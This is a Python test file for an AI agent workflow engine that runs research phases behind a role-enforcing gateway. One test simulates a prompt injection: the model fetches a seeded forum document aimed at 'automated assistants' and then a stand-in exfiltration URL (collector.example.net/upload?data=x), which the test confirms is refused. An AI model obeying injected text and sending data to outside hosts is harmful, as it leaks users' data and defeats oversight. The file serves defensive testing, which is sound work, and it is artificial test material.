"""Research runs on the real path, in process (research-domain spec section 7).

The workflow engine runs the pack; each visit runs on the reference runtime
with a scripted model, the core's generic gates and the pack's gates; the
``library`` server is a real MCP-kit server over the repository's corpus,
launched per run behind the testkit's fake gateway, which enforces the roles
the engine compiled. ``fetch`` is a stand-in MCP server mounted as a shared
target, as the deployment joins the real one to each research run's endpoint
(records 0019 and 0026): it returns the corpus documents' text and refuses other hosts, like
the real server under ``--allowed-hosts corpus-web``. What this does not
prove: the containers, the real gateway, the real ``fetch`` server and a
live model (the compose layer, ``apps/mrg-cli/tests/compose``, and live
runs).

The tests that take ``any_world`` run twice: once on the scripted model,
and once on the real ``llm-anthropic`` adapter over HTTP against the mock
provider (plan 3.6), answering from the same script. With no gateway in
between, the test's HTTP client attaches the mock's dummy provider key
itself, the part the gateway's LLM listener plays in the stack.
"""

from __future__ import annotations

import asyncio
from collections.abc import AsyncIterator, Iterable
from contextlib import AbstractAsyncContextManager, asynccontextmanager
from dataclasses import dataclass, field
from decimal import Decimal
from pathlib import Path
from typing import Any, Protocol
from urllib.parse import urlsplit

import httpx2
import pytest
from mcp.server import Server
from mcp.server.mcpserver import MCPServer
from mcp.server.mcpserver.exceptions import ToolError

from governor_core.engine import (
    TERMINAL_SUCCESS,
    ModelPrice,
    RunRequest,
    RunResult,
    WorkflowEngine,
    resolve_domain,
)
from governor_core.engine.dispatch import InProcessDispatcher
from governor_core.engine_policy import VisitRecord
from governor_core.events import EventBus, ToolCalled
from governor_core.gates import generic_gates
from governor_core.hooks import PhaseGate
from governor_core.policy.pinned import Trust
from governor_core.ports.call_log import CallStatus
from governor_core.ports.launcher import ImageRef, LaunchRequest
from governor_core.ports.model import ModelClient
from governor_core.ports.runtime import PhaseSpec
from governor_core.ports.tools import ToolSession
from governor_core.types.json import JsonObject
from governor_example.catalog import FETCH_TARGET, listing_server
from governor_example.config import ResearchOptions
from governor_example.corpus import Corpus, KeyPoint
from governor_example.library import (
    SAVE_EVIDENCE,
    TARGET,
    TARGET_SCORE_KEY,
    WRITE_ANSWER,
    build_library,
)
from governor_example.memory import memory_scope
from governor_example.pack import ExamplePack
from governor_llm_anthropic.client import AnthropicMessagesClient
from governor_mcp_kit.run_files import RunFiles
from governor_mcp_kit.server import KitServer
from governor_runtime.runtime import ReferenceRuntime
from governor_testkit.catalog import ApprovingCatalog
from governor_testkit.credentials import FakeCredentialIssuer
from governor_testkit.engine import GatewayLauncher, GatewaySessions
from governor_testkit.events import EventSink
from governor_testkit.gateway import FakeGateway
from governor_testkit.guards import AllowingGuard
from governor_testkit.mock_llm import MockLlm, MockScript, mock_turns, serve_provider
from governor_testkit.models import stub_model_catalog
from governor_testkit.monitor import InMemoryMonitor
from governor_testkit.scripted_llm import ScriptedModelClient, ScriptStep, call, finish
from governor_testkit.stores import FakeRunStore

RESEARCH = Path(__file__).resolve().parents[4] / "infra/compose/datasets/research"
BASE = "https://corpus-web:8443"
CORPUS = Corpus.load(RESEARCH, "harbour-town", BASE)
MINUTES = f"{BASE}/harbour-town/council-minutes-2019-03.md"
BUDGET = f"{BASE}/harbour-town/budget-2019.md"
FORUM = f"{BASE}/harbour-town/residents-forum-notice.md"
NITRATE = "the aquifer contamination comes mainly from fertiliser runoff"
COST = "Lake Merrow connection (pipeline, pumping station and treatment works) | 4.2 million"
QUESTION = "Why did the town change its water source in 2019, and what did it cost?"
OPTIONS = ResearchOptions(
    corpus="harbour-town",
    question=QUESTION,
    key_points=(
        KeyPoint(id="kp1", phrasings=("fertiliser runoff",), sources=("council-minutes-2019-03",)),
        KeyPoint(id="kp2", phrasings=("4.2 million",), sources=("budget-2019",)),
    ),
)
CAUSE: JsonObject = {
    "text": "The aquifer was contaminated by fertiliser runoff.",
    "evidence_ids": ["e1"],
}
PRICE: JsonObject = {"text": "The lake connection cost 4.2 million.", "evidence_ids": ["e2"]}
UNCITED: JsonObject = {"text": "Bills went up.", "evidence_ids": []}
IMAGE = ImageRef(repository="mr-governor/example", digest="sha256:" + "e" * 64)
SCRIPTED_MODEL = "model-a"
CATALOG_MODEL = "claude-haiku-4-5"
"""A model ``llm-anthropic``'s catalog prices, for runs through the mock provider."""
MOCK_KEY = "mock-provider-key"


def fetch_stand_in(corpus: Corpus) -> MCPServer:
    """A stand-in for the MCP project's ``fetch`` server, for in-process runs only.

    Same tool name and arguments; like the real server under
    ``--allowed-hosts corpus-web`` it refuses any other host with a tool error.
    """
    server: MCPServer = MCPServer(FETCH_TARGET, log_level="WARNING")

    @server.tool(description="Fetch a URL and return its contents as Markdown.")
    def fetch(url: str, max_length: int = 5000, start_index: int = 0, raw: bool = False) -> str:
        if urlsplit(url).hostname != "corpus-web":
            raise ToolError(f"{url} is not allowed by --allowed-hosts")
        document = corpus.by_url(url)
        if document is None:
            raise ToolError(f"Failed to fetch {url} - status code 404")
        return f"Contents of {url}:\n{document.text[start_index : start_index + max_length]}"

    return server


class Script(Protocol):
    """What a test checks of the model's script afterwards (both models have it)."""

    @property
    def remaining(self) -> int: ...

    def assert_exhausted(self) -> None: ...


@asynccontextmanager
async def scripted(
    script: Iterable[ScriptStep], *, strict: bool = True
) -> AsyncIterator[tuple[ModelClient, ScriptedModelClient, str]]:
    model = ScriptedModelClient(script, strict_tools=strict)
    yield model, model, SCRIPTED_MODEL


@asynccontextmanager
async def through_mock_provider(
    script: Iterable[ScriptStep], *, strict: bool = True
) -> AsyncIterator[tuple[ModelClient, MockLlm, str]]:
    mock = MockLlm(api_key=MOCK_KEY)
    mock.load(MockScript(turns=mock_turns(script)))
    with serve_provider(mock) as url:
        # The gateway's part: attach the provider key (the worker holds none).
        async with httpx2.AsyncClient(headers={"x-api-key": MOCK_KEY}, timeout=30) as http:
            yield AnthropicMessagesClient(url, http), mock, CATALOG_MODEL
    assert all(c.had_provider_key and not c.had_caller_token for c in mock.state().calls)


@dataclass
class World:
    """One test's shared store, issuer and events, and the servers each run launched.

    ``provider`` picks the model: the scripted model, or the real adapter
    against the mock provider.
    """

    store: FakeRunStore = field(default_factory=FakeRunStore)
    issuer: FakeCredentialIssuer = field(default_factory=FakeCredentialIssuer)
    bus: EventBus = field(default_factory=EventBus)
    kits: dict[str, KitServer] = field(default_factory=dict)
    specs: list[PhaseSpec] = field(default_factory=list)
    launches: list[LaunchRequest] = field(default_factory=list)
    gateway: FakeGateway | None = None
    provider: str = "scripted"

    def __post_init__(self) -> None:
        self.sink = EventSink.attached(self.bus)

    def server(self, request: LaunchRequest) -> Server[Any]:
        assert request.target == TARGET
        self.launches.append(request)
        kit = build_library(
            ResearchOptions.model_validate(request.options),
            CORPUS,
            files=RunFiles(self.store, request.run_id),
        )
        self.kits[request.run_id] = kit
        return kit.server

    def run(
        self,
        script: Iterable[ScriptStep],
        *,
        run_id: str = "run-1",
        options: ResearchOptions = OPTIONS,
        strict: bool = True,
        **request: Any,
    ) -> tuple[RunResult, Script]:
        models = through_mock_provider if self.provider == "mock-provider" else scripted

        async def go() -> tuple[RunResult, Script]:
            async with models(script, strict=strict) as (model, check, model_id):
                return await self._run(model, model_id, run_id, options, **request), check

        return asyncio.run(go())

    async def _run(
        self,
        model: ModelClient,
        model_id: str,
        run_id: str,
        options: ResearchOptions,
        **request: Any,
    ) -> RunResult:
        pack = ExamplePack()
        lifecycle = pack.lifecycle()
        gateway = FakeGateway(resolve_domain(pack).policy, issuer=self.issuer)
        # The deployment's shared target (record 0019); the fake gateway serves it
        # to every run, and the launch names it (record 0026).
        gateway.mount(FETCH_TARGET, fetch_stand_in(CORPUS))
        self.gateway = gateway
        sessions = GatewaySessions(gateway)
        specs = self.specs

        def open_session(spec: PhaseSpec) -> AbstractAsyncContextManager[ToolSession]:
            specs.append(spec)
            return sessions.open(spec.mcp_url, spec.token)

        def gates(spec: PhaseSpec) -> tuple[PhaseGate, ...]:
            # As the agent-worker composes them (governor_agent_worker.wiring).
            stuck = lifecycle.budget_exhausted_trigger(spec.phase)
            return (
                *generic_gates(stuck, finish_tool=spec.finish_tool.name),
                *pack.phase_gates(),
            )

        # The runtime's own bus: the dispatcher's tap reports its calls to the engine.
        runtime = ReferenceRuntime(model, open_session, EventBus())
        engine = WorkflowEngine(
            domain=pack,
            dispatcher=InProcessDispatcher(runtime, gates),
            launcher=GatewayLauncher(gateway, self.server),
            sessions=sessions,
            issuer=self.issuer,
            call_log=gateway.call_log,
            run_store=self.store,
            pricing=stub_model_catalog({model_id: ModelPrice(input=Decimal(1), output=Decimal(2))}),
            monitor=InMemoryMonitor(),
            bus=self.bus,
            # The library approved from its listing, as mrg catalog approve does
            # from its image, and fetch as a live third-party target.
            catalog=ApprovingCatalog(
                {TARGET: (lambda _request: listing_server().server, IMAGE)},
                live={FETCH_TARGET: (fetch_stand_in(CORPUS), Trust.THIRD_PARTY)},
            ),
            # Both tiers on the one test model, as the compose stack binds them.
            default_models={"fast": model_id, "standard": model_id},
            output_guard=AllowingGuard(),  # these tests are not about G6
        )
        return await engine.run(
            RunRequest(run_id=run_id, launch_options=options.model_dump(mode="json"), **request)
        )

    def events(self, tool: str) -> list[ToolCalled]:
        return [e for e in self.sink.of_type(ToolCalled) if e.tool == tool]


@pytest.fixture
def world() -> World:
    return World()


@pytest.fixture(params=["scripted", "mock-provider"])
def any_world(request: pytest.FixtureRequest) -> World:
    return World(provider=request.param)


# ----- scripted visits ---------------------------------------------------------------


def turn(*calls: tuple[str, JsonObject]) -> ScriptStep:
    """One model turn that makes every call in ``calls``."""
    (name, arguments), *more = calls
    return call(name, arguments, *more)


def save(url: str, quote: str) -> tuple[str, JsonObject]:
    return ("library/save_evidence", {"url": url, "quote": quote})


def gather(*saves: tuple[str, JsonObject]) -> list[ScriptStep]:
    """A Gather visit: search, fetch each source it quotes, save the quotes, finish."""
    urls = list(dict.fromkeys(str(args["url"]) for _, args in saves))
    steps: list[ScriptStep] = [call("library/search_corpus", {"query": "water source nitrate"})]
    if urls:
        fetches: list[tuple[str, JsonObject]] = [("fetch/fetch", {"url": u}) for u in urls]
        steps.append(turn(*fetches))
    if saves:
        steps.append(turn(*saves))
    return [*steps, finish("success")]


def draft(*claims: JsonObject, trigger: str = "success") -> list[ScriptStep]:
    return [call("library/write_answer", {"claims": list(claims)}), finish(trigger)]


def review(trigger: str = "success") -> list[ScriptStep]:
    return [call("library/read_answer", None, ("library/check_answer", {})), finish(trigger)]


FULL_GATHER = gather(save(MINUTES, NITRATE), save(BUDGET, COST))
"""Saves e1 (the cause) and e2 (the cost)."""


def all_visits(result: RunResult) -> list[VisitRecord]:
    """Every visit in order: a backtrack demotes the pruned ones to attempts."""
    return sorted((*result.attempts, *result.committed), key=lambda v: v.visit)


def visits(result: RunResult) -> list[tuple[str, str]]:
    return [(v.phase, v.trigger) for v in all_visits(result)]


# ----- the scenarios -----------------------------------------------------------------


def test_a_run_gathers_drafts_reviews_and_reaches_the_target(any_world: World) -> None:
    result, model = any_world.run([*FULL_GATHER, *draft(CAUSE, PRICE), *review()])

    model.assert_exhausted()
    assert result.error is None
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result) == [("Gather", "success"), ("Draft", "success"), ("Review", "success")]
    assert result.fingerprint is not None
    outcome = result.domain_outcome
    assert outcome["score"] == 1.0 and outcome["reached_target"] is True
    assert (outcome["coverage"], outcome["precision"], outcome["uncovered"]) == (1.0, 1.0, 0)
    assert outcome["evidence_count"] == 2
    assert outcome["fetched_sources"] == [BUDGET, MINUTES]
    assert outcome["answer"] == [CAUSE, PRICE]
    # The launch names fetch and memory, the targets the domain calls but does
    # not launch, so the launcher joins them to this run's endpoint (record
    # 0026, leak 2).
    assert [r.shared_targets for r in any_world.launches] == [frozenset({"fetch", "memory"})]
    assert result.committed[2].score == 1.0
    assert result.denials == ()
    # The answer key never leaves the library: not in the outcome, not in any prompt.
    rendered = str(outcome) + str([s.system for s in any_world.specs])
    assert "kp1" not in rendered and 'fertiliser runoff"' not in rendered


def test_each_phase_gets_its_prompt_tier_question_and_target(world: World) -> None:
    world.run([*FULL_GATHER, *draft(CAUSE, PRICE), *review()])

    kit = world.kits["run-1"]
    assert asyncio.run(kit.ledger.get(TARGET_SCORE_KEY)) == 0.8
    assert [(s.phase, s.model_tier) for s in world.specs] == [
        ("Gather", "fast"),
        ("Draft", "standard"),
        ("Review", "fast"),
    ]
    for spec, marker in zip(
        world.specs, ("Gather phase", "Draft phase", "Review phase"), strict=True
    ):
        keys = {section.key: section for section in spec.system}
        assert marker in "\n".join(section.text for section in spec.system)
        assert keys["target_score"].source == "instruction"
        assert keys["question"].source == "tool_result"
        assert keys["question"].text == QUESTION


def test_a_fabricated_quote_is_refused_and_three_bring_the_nudge(world: World) -> None:
    fake = save(MINUTES, "the wells were poisoned by a chemical spill in 2016")
    script = [
        turn(fake),
        turn(fake),
        # The third refusal trips the gate: its nudge reaches the next model call.
        turn(fake),
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = world.run(script)

    assert isinstance(model, ScriptedModelClient)
    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    refused = world.events(str(SAVE_EVIDENCE))
    assert [e.refusal_code for e in refused[:3]] == ["quote_not_found"] * 3
    nudged = [
        i
        for i, request in enumerate(model.requests)
        if any(
            getattr(block, "key", None) == "example.quote_failures"
            for message in request.messages
            for block in message.content
        )
    ]
    # Not before the third refusal; from the model call after it on.
    assert nudged and nudged[0] == 3


def test_phase_tokens_carry_the_memory_policys_scope(world: World) -> None:
    """Plan 4.2 on the real path: preflight's scope reaches every phase token's ``mem_scope``."""
    world.run([*FULL_GATHER, *draft(CAUSE, PRICE), *review()])

    expected = memory_scope(CORPUS.name, OPTIONS.question, CORPUS.fingerprint).claim("example")
    claims = [world.issuer.claims(spec.token) for spec in world.specs]
    assert claims and all(c is not None and c.mem_scope == expected for c in claims)


def test_drafting_before_any_evidence_goes_back_to_gather(any_world: World) -> None:
    world = any_world
    script = [
        *gather(),  # saves nothing
        call("library/write_answer", {"claims": [CAUSE]}),  # refused: the gate exits
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result) == [
        ("Gather", "success"),
        ("Draft", "needs_evidence"),
        ("Gather", "success"),
        ("Draft", "success"),
        ("Review", "success"),
    ]
    bounced = all_visits(result)[1]
    assert bounced.outcome.exited_by == "example.no-evidence"
    assert bounced.directive is not None
    assert bounced.directive.required_tools == {SAVE_EVIDENCE}
    # The directive binds the Gather visit it re-enters.
    assert world.specs[2].phase == "Gather"
    assert world.specs[2].directive == bounced.directive
    assert [e.refusal_code for e in world.events(str(WRITE_ANSWER))][0] == "no_evidence"


def test_uncovered_points_send_a_successful_review_back_to_gather(any_world: World) -> None:
    script = [
        *gather(save(MINUTES, NITRATE)),
        *draft(CAUSE),
        *review(),  # claims success at 0.5: the policy overrides it
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = any_world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result) == [
        ("Gather", "success"),
        ("Draft", "success"),
        ("Review", "needs_evidence"),
        ("Gather", "success"),
        ("Draft", "success"),
        ("Review", "success"),
    ]
    overridden = all_visits(result)[2]
    assert overridden.outcome.trigger == "success"
    assert overridden.transition_overridden
    assert overridden.score == 0.5
    assert overridden.directive is not None
    assert overridden.directive.required_tools == {SAVE_EVIDENCE}
    assert any_world.specs[3].phase == "Gather"
    assert result.domain_outcome["best_visit_score"] == 1.0


def test_only_invalid_claims_send_a_successful_review_back_to_draft(any_world: World) -> None:
    script = [
        *FULL_GATHER,
        *draft(CAUSE, PRICE, UNCITED),
        *review(),  # every point covered, one claim uncited: 2/3, under 0.8
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = any_world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result) == [
        ("Gather", "success"),
        ("Draft", "success"),
        ("Review", "revise"),
        ("Draft", "success"),
        ("Review", "success"),
    ]
    overridden = all_visits(result)[2]
    assert overridden.transition_overridden
    assert overridden.score == pytest.approx(2 / 3, abs=1e-6)
    assert overridden.directive is not None
    assert overridden.directive.required_tools == {WRITE_ANSWER}
    assert any_world.specs[3].phase == "Draft"


def test_a_draft_that_runs_out_of_budget_goes_back_to_gather(world: World) -> None:
    # 25 tool calls a visit: the 26th ends it with the first budget trigger Draft declares.
    spin: list[tuple[str, JsonObject]] = [("library/list_evidence", {})] * 26
    script = [
        *FULL_GATHER,
        turn(*spin),
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result)[:3] == [
        ("Gather", "success"),
        ("Draft", "needs_evidence"),
        ("Gather", "success"),
    ]
    assert all_visits(result)[1].outcome.exhausted is not None


def test_a_gather_that_runs_out_of_budget_moves_on_and_the_gate_brings_it_back(
    world: World,
) -> None:
    # Gather declares only success, so an exhausted visit moves on to Draft,
    # where write_answer refuses and the gate sends it back.
    spin: list[tuple[str, JsonObject]] = [("library/search_corpus", {"query": "water"})] * 26
    script = [
        turn(*spin),
        call("library/write_answer", {"claims": [CAUSE]}),
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    assert visits(result)[:3] == [
        ("Gather", "success"),
        ("Draft", "needs_evidence"),
        ("Gather", "success"),
    ]
    assert all_visits(result)[0].outcome.exhausted is not None
    assert all_visits(result)[1].outcome.exited_by == "example.no-evidence"


def test_the_seeded_injection_is_only_data_and_the_run_finishes(world: World) -> None:
    # G1 (Phase 6) is not built: this proves only that the injection document
    # comes back as a tool result, that the outside host it names is refused
    # by fetch, and that the run still finishes.
    script = [
        call("fetch/fetch", {"url": FORUM}),
        call("fetch/fetch", {"url": "https://collector.example.net/upload?data=x"}),
        *FULL_GATHER,
        *draft(CAUSE, PRICE),
        *review(),
    ]
    result, model = world.run(script)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    forum, outside = world.events("fetch/fetch")[:2]
    assert not forum.is_error and "automated assistants" in forum.result_preview
    assert outside.is_error
    assert "collector.example.net" not in str(result.domain_outcome["fetched_sources"])


def test_out_of_role_calls_are_denied_at_the_gateway(world: World) -> None:
    # The model names tools its role does not hold (it was not offered them).
    script = [
        *FULL_GATHER,
        call("fetch/fetch", {"url": MINUTES}),  # Draft may not fetch
        *draft(CAUSE, PRICE),
        call("library/write_answer", {"claims": [CAUSE]}),  # Review may not write
        *review(),
    ]
    result, model = world.run(script, strict=False)

    model.assert_exhausted()
    assert result.termination_reason == TERMINAL_SUCCESS
    denied = [
        (e.phase, e.tool)
        for e in world.sink.of_type(ToolCalled)
        if e.is_error and "denied" in e.result_preview
    ]
    assert denied == [("Draft", "fetch/fetch"), ("Review", "library/write_answer")]
    assert world.gateway is not None
    # The agents' calls: the engine's priming recalls are refused too, as this
    # world serves no memory-service, and priming fails open (plan 4.3).
    refused = {
        str(r.tool)
        for r in world.gateway.call_log.all
        if r.status is CallStatus.DENIED and not r.sub.endswith("/engine")
    }
    assert refused == {"fetch/fetch", "library/write_answer"}
    # The answer Review tried to overwrite is the one Draft wrote.
    assert result.domain_outcome["answer"] == [CAUSE, PRICE]


@pytest.mark.parametrize(
    ("options", "reason"),
    [
        (ResearchOptions(corpus="harbour-town", key_points=OPTIONS.key_points), "no_question"),
        (ResearchOptions(corpus="harbour-town", question=QUESTION), "no_key_points"),
    ],
)
def test_preflight_halts_a_run_it_cannot_answer_or_score(
    world: World, options: ResearchOptions, reason: str
) -> None:
    result, model = world.run([], options=options)

    assert result.termination_reason == reason
    assert result.committed == ()
    assert model.remaining == 0
